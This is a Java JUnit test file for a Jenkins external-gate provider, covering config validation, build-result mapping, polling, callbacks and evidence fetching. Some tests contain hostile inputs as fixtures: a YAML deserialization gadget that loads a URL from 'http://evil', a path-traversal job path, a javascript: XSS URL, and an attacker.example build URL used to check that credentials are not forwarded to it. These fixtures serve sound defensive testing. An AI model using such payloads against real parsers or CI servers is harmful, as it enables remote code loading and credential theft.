package ru.hgd.sdlc.externalgate;

import com.fasterxml.jackson.databind.ObjectMapper;
import org.junit.jupiter.api.Test;
import ru.hgd.sdlc.adapters.externalgate.jenkins.JenkinsExternalGateProvider;
import ru.hgd.sdlc.application.externalgate.port.ExternalGateProviderPort;
import ru.hgd.sdlc.domain.externalgate.ExternalGateCompletionMode;
import ru.hgd.sdlc.domain.shared.ValidationException;

import java.time.Duration;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.UUID;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

class JenkinsExternalGateProviderTest {

    private final JenkinsExternalGateProvider provider = new JenkinsExternalGateProvider();

    private static final String VALID_POLLING_YAML = """
            connection:
              baseUrl: https://jenkins.preview.internal
              username: svc-hgsdlc
            job:
              path: payments/preview-e2e
              parameters:
                ENVIRONMENT: preview
            completion:
              mode: polling
              timeout: 45m
              polling:
                interval: 10s
            """;

    @Test
    void rejectsUnknownRootKeysAndOversizedConfig() {
        String unknownRoot = VALID_POLLING_YAML + "\nextra_key:\n  something: 1\n";
        assertThatThrownBy(() -> provider.parseAndValidate(unknownRoot))
                .isInstanceOf(ValidationException.class)
                .hasMessageContaining("Unknown root key")
                .hasMessageContaining("extra_key");

        assertThatThrownBy(() -> provider.parseAndValidate("x".repeat(20_000)))
                .isInstanceOf(ValidationException.class)
                .hasMessageContaining("exceeds");
    }

    @Test
    void unknownBuildResultIsTechnicalFailureNotRework() {
        // ABORTED/NOT_BUILT/мусор — не бизнес-вердикт: ProtocolException c
        // retryable=false ведёт в technicalFailure (failure-узел), не в rework
        for (String result : new String[] {"ABORTED", "NOT_BUILT", "SOMETHING_ODD"}) {
            assertThatThrownBy(() -> provider.parseCallback(
                            provider.parseAndValidate(VALID_POLLING_YAML),
                            "{\"building\":false,\"result\":\"" + result + "\"}", "evt"))
                    .isInstanceOf(ExternalGateProviderPort.ProtocolException.class)
                    .satisfies(ex -> assertThat(((ExternalGateProviderPort.ProtocolException) ex).isRetryable())
                            .isFalse());
        }
        // FAILURE и UNSTABLE остаются бизнес-отказами (rework)
        for (String result : new String[] {"FAILURE", "UNSTABLE"}) {
            var outcome = provider.parseCallback(
                    provider.parseAndValidate(VALID_POLLING_YAML),
                    "{\"building\":false,\"result\":\"" + result + "\"}", "evt");
            assertThat(((ExternalGateProviderPort.CallbackTerminal) outcome).terminal().outcome())
                    .isEqualTo(ExternalGateProviderPort.GateOutcome.REWORK);
        }
    }

    @Test
    void parsesAndValidatesPollingConfig() {
        var config = provider.parseAndValidate(VALID_POLLING_YAML);
        assertThat(config.completionMode()).isEqualTo(ExternalGateCompletionMode.POLLING);
        assertThat(config.timeout()).isEqualTo(Duration.ofMinutes(45));
        assertThat(config.pollInterval()).isEqualTo(Duration.ofSeconds(10));
    }

    @Test
    void rejectsInvalidModeAndReservedParameters() {
        String brokenMode = VALID_POLLING_YAML.replace("mode: polling", "mode: webhook");
        assertThatThrownBy(() -> provider.parseAndValidate(brokenMode))
                .isInstanceOf(ValidationException.class)
                .hasMessageContaining("polling or callback");

        String reserved = VALID_POLLING_YAML.replace("ENVIRONMENT: preview", "HGSDLC_GATE_ID: hack");
        assertThatThrownBy(() -> provider.parseAndValidate(reserved))
                .isInstanceOf(ValidationException.class)
                .hasMessageContaining("HGSDLC_");
    }

    @Test
    void buildsNestedJobUrlAndRunContextParameters() {
        var config = provider.parseAndValidate(VALID_POLLING_YAML);
        var request = provider.buildTriggerRequest(
                config,
                "secret-token",
                new ExternalGateProviderPort.TriggerContext(
                        UUID.fromString("00000000-0000-0000-0000-000000000001"),
                        null,
                        null,
                        new ExternalGateProviderPort.RunContextParams(
                                UUID.fromString("00000000-0000-0000-0000-000000000002"),
                                "run/abc",
                                Map.of("payments", "run/pay-1", "web", "run/web-1"))));
        assertThat(request.url())
                .isEqualTo("https://jenkins.preview.internal/job/payments/job/preview-e2e/buildWithParameters");
        assertThat(request.body())
                .contains("ENVIRONMENT=preview")
                .contains("HGSDLC_RUN_BRANCH=run%2Fabc")
                .contains("HGSDLC_REPO_PAYMENTS_BRANCH=run%2Fpay-1")
                .contains("HGSDLC_RUN_ID=00000000-0000-0000-0000-000000000002");
        // polling-режим: callback-параметров быть не должно
        assertThat(request.body()).doesNotContain("HGSDLC_CALLBACK");
        // секрет уходит в Basic auth, а не в body
        assertThat(request.headers()).containsKey("Authorization");
        assertThat(request.body()).doesNotContain("secret-token");
    }

    @Test
    void callbackModeAddsOneTimeTokenToBody() {
        String yaml = VALID_POLLING_YAML.replace("mode: polling", "mode: callback")
                .replace("  polling:\n    interval: 10s", "  callback:\n    contextPlacement: body");
        var config = provider.parseAndValidate(yaml);
        var request = provider.buildTriggerRequest(
                config, "s", new ExternalGateProviderPort.TriggerContext(
                        UUID.fromString("00000000-0000-0000-0000-000000000003"),
                        "https://hgsdlc.internal/api/external-gates/callback/jenkins",
                        "one-time-token",
                        new ExternalGateProviderPort.RunContextParams(null, "main", Map.of())));
        assertThat(request.body())
                .contains("HGSDLC_GATE_ID=00000000-0000-0000-0000-000000000003")
                .contains("HGSDLC_CALLBACK_TOKEN=one-time-token");
    }

    @Test
    void triggerOutcomeClassifiesAuthAndUnavailable() {
        var config = provider.parseAndValidate(VALID_POLLING_YAML);
        assertThat(provider.parseTriggerResponse(config,
                        new ExternalGateProviderPort.ExternalGateHttpResponse(201,
                                Map.of("Location", "https://j/queue/item/487/"), null))
                .accepted()).isTrue();
        assertThat(provider.parseTriggerResponse(config,
                        new ExternalGateProviderPort.ExternalGateHttpResponse(401, Map.of(), null))
                .errorCode()).isEqualTo("AUTH_FAILURE");
        assertThat(provider.parseTriggerResponse(config,
                        new ExternalGateProviderPort.ExternalGateHttpResponse(503, Map.of(), null))
                .errorCode()).isEqualTo("PROVIDER_UNAVAILABLE");
    }

    @Test
    void pollOutcomeCoversQueuePendingExecutableAndTerminalResults() {
        var config = provider.parseAndValidate(VALID_POLLING_YAML);
        assertThat(provider.parsePollResponse(config, response(200, """
                {"id": 487, "cancelled": false, "why": "waiting", "executable": null}
                """))).isInstanceOf(ExternalGateProviderPort.PollPending.class);

        assertThat(provider.parsePollResponse(config, response(200, """
                {"id": 487, "cancelled": false, "executable": {"number": 1924, "url": "https://j/b/1924/"}}
                """)))
                .isEqualTo(new ExternalGateProviderPort.PollPending("BUILD", "https://j/b/1924/"));

        assertThat(provider.parsePollResponse(config, response(200, """
                {"building": true, "result": null}
                """))).isInstanceOf(ExternalGateProviderPort.PollPending.class);

        var success = provider.parsePollResponse(config, response(200,
                "{\"building\": false, \"result\": \"SUCCESS\", \"number\": 7}"));
        assertThat(success).isInstanceOf(ExternalGateProviderPort.PollTerminal.class);
        assertThat(((ExternalGateProviderPort.PollTerminal) success).terminal().outcome())
                .isEqualTo(ExternalGateProviderPort.GateOutcome.SUCCESS);

        var unstable = provider.parsePollResponse(config, response(200,
                "{\"building\": false, \"result\": \"UNSTABLE\"}"));
        assertThat(((ExternalGateProviderPort.PollTerminal) unstable).terminal().outcome())
                .isEqualTo(ExternalGateProviderPort.GateOutcome.REWORK);

        // 404 queue item — техническая ошибка протокола LOCATOR_LOST
        assertThatThrownBy(() -> provider.parsePollResponse(config, response(404, null)))
                .isInstanceOf(ExternalGateProviderPort.ProtocolException.class)
                .satisfies(ex -> assertThat(((ExternalGateProviderPort.ProtocolException) ex).code())
                        .isEqualTo("LOCATOR_LOST"));
    }

    @Test
    void rejectsDangerousYamlTagsAndPathTraversal() {
        // YAML-инъекция: произвольные теги SafeConstructor отвергает
        assertThatThrownBy(() -> provider.parseAndValidate(
                "connection:\n  baseUrl: http://j\n  username: u\njob:\n  path: a/b\n"
                        + "completion:\n  mode: polling\n  timeout: 5m\n  polling:\n    interval: 10s\n"
                        + "extra: !!javax.script.ScriptEngineManager [!!java.net.URL [\"http://evil\"]]\n"))
                .isInstanceOf(ru.hgd.sdlc.domain.shared.ValidationException.class);
        // job.path с traversal отклоняется (защита от выхода за пределы джобы)
        assertThatThrownBy(() -> provider.parseAndValidate(
                "connection:\n  baseUrl: http://j\n  username: u\njob:\n  path: ../other/job\n"
                        + "completion:\n  mode: polling\n  timeout: 5m\n  polling:\n    interval: 10s\n"))
                .isInstanceOf(ru.hgd.sdlc.domain.shared.ValidationException.class)
                .hasMessageContaining("plain folder/job path");
    }

    @Test
    void callbackParsingIgnoresProgressAndMapsFailureToRework() {
        var config = provider.parseAndValidate(VALID_POLLING_YAML);
        assertThat(provider.parseCallback(config, "{\"building\": true}", "e1"))
                .isInstanceOf(ExternalGateProviderPort.CallbackIgnored.class);

        var terminal = provider.parseCallback(config,
                "{\"gate_id\": \"x\", \"building\": false, \"result\": \"FAILURE\", \"build_number\": 1924}",
                "e2");
        assertThat(terminal).isInstanceOf(ExternalGateProviderPort.CallbackTerminal.class);
        assertThat(((ExternalGateProviderPort.CallbackTerminal) terminal).terminal().outcome())
                .isEqualTo(ExternalGateProviderPort.GateOutcome.REWORK);
    }

    @Test
    void decisionUsesTestReportCountsForReworkReason() throws Exception {
        var config = provider.parseAndValidate(VALID_POLLING_YAML);
        var terminal = new ExternalGateProviderPort.TerminalResult(
                ExternalGateProviderPort.GateOutcome.REWORK, "FAILURE", 1924,
                "https://jenkins/job/payments/job/preview-e2e/1924/");
        String report = new ObjectMapper().writeValueAsString(new ObjectMapper().readTree("""
                {"failCount": 3, "passCount": 125, "skipCount": 0,
                 "suites": [{"cases": [
                    {"className": "CheckoutContractTest", "name": "rejectsExpiredCard",
                     "status": "FAILED", "errorDetails": "expected 422 but was 500"},
                    {"className": "OtherTest", "name": "passes", "status": "PASSED"}
                 ]}]}
                """));
        var decision = provider.buildDecision(config, terminal,
                Map.of("https://j/1924/testReport/api/json",
                        new ExternalGateProviderPort.ExternalGateHttpResponse(200, Map.of(), report)));
        assertThat(decision.reasonCode()).isEqualTo("JENKINS_TEST_FAILURE");
        assertThat(decision.reasonMessage()).contains("3 of 128");
        assertThat(decision.reasonDetails().path("tests").path("failed").asInt()).isEqualTo(3);
        assertThat(decision.reasonDetails().path("tests").path("failures").get(0)
                .path("test_name").asText()).isEqualTo("rejectsExpiredCard");
    }

    @Test
    void evidenceRequestsRejectForeignBuildUrlAndRebuildFromNumber() {
        var config = provider.parseAndValidate(VALID_POLLING_YAML);
        var terminal = new ExternalGateProviderPort.TerminalResult(
                ExternalGateProviderPort.GateOutcome.REWORK, "FAILURE", 7,
                "https://attacker.example/job/x/7/");
        List<ExternalGateProviderPort.ExternalGateHttpRequest> requests =
                provider.buildEvidenceRequests(config, terminal, "token");
        // credential-forwarding: Basic-заголовки едут только на сконфигурированный Jenkins
        assertThat(requests).isNotEmpty();
        requests.forEach(request -> assertThat(request.url())
                .startsWith("https://jenkins.preview.internal/"));
        assertThat(requests.get(0).url())
                .isEqualTo("https://jenkins.preview.internal/job/payments/job/preview-e2e/7"
                        + "/artifact/hgsdlc-gate-result.json");
    }

    @Test
    void evidenceRequestsDroppedWhenForeignUrlAndNoBuildNumber() {
        var config = provider.parseAndValidate(VALID_POLLING_YAML);
        var terminal = new ExternalGateProviderPort.TerminalResult(
                ExternalGateProviderPort.GateOutcome.REWORK, "FAILURE", null,
                "https://attacker.example/job/x/7/");
        assertThat(provider.buildEvidenceRequests(config, terminal, "token")).isEmpty();
    }

    @Test
    void decisionDoesNotExposeForeignBuildUrl() throws Exception {
        var config = provider.parseAndValidate(VALID_POLLING_YAML);
        // javascript:-ссылка из внешнего ответа не должна доехать до step_summary
        var terminal = new ExternalGateProviderPort.TerminalResult(
                ExternalGateProviderPort.GateOutcome.REWORK, "UNSTABLE", 33,
                "javascript:alert(document.domain)");
        var decision = provider.buildDecision(config, terminal, Map.of());
        assertThat(decision.reasonDetails().path("build_url").asText(""))
                .isEqualTo("https://jenkins.preview.internal/job/payments/job/preview-e2e/33");
        assertThat(decision.reasonDetails().path("report_url").asText(""))
                .isEqualTo("https://jenkins.preview.internal/job/payments/job/preview-e2e/33/testReport/");
    }

    private static ExternalGateProviderPort.ExternalGateHttpResponse response(int code, String body) {
        return new ExternalGateProviderPort.ExternalGateHttpResponse(code, Map.of(), body);
    }
}
